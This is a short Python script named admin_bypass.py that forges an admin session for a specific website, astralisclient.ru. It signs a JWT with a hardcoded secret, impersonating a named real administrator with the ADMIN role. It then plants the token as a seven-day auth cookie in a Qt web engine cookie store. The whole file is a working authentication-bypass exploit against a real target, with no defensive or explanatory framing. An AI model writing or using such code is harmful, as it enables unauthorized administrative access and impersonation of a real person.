#1# admin_bypass.py
import jwt
import time
from PyQt6.QtCore import QDateTime
from PyQt6.QtWebEngineCore import QWebEngineCookieStore
from PyQt6.QtNetwork import QNetworkCookie

JWT_SECRET = "astralis_super_secret_key_999"
COOKIE_NAME = "auth_token"
DOMAIN = ".astralisclient.ru"

# Данные реального админа из профиля
REAL_USER_ID = 1
REAL_USERNAME = "Xoady"

def build_xoady_jwt():
    payload = {
        "id": REAL_USER_ID,
        "username": REAL_USERNAME,
        "role": "ADMIN",
        "iat": int(time.time())
    }
    return jwt.encode(payload, JWT_SECRET, algorithm="HS256")

def inject_xoady_cookie(cookie_store: QWebEngineCookieStore):
    token = build_xoady_jwt()
    cookie = QNetworkCookie(COOKIE_NAME.encode(), token.encode())
    cookie.setDomain(DOMAIN)
    cookie.setPath("/")
    cookie.setExpirationDate(QDateTime.currentDateTime().addDays(7))
    cookie.setSecure(False)
    cookie.setHttpOnly(False)
    cookie_store.setCookie(cookie)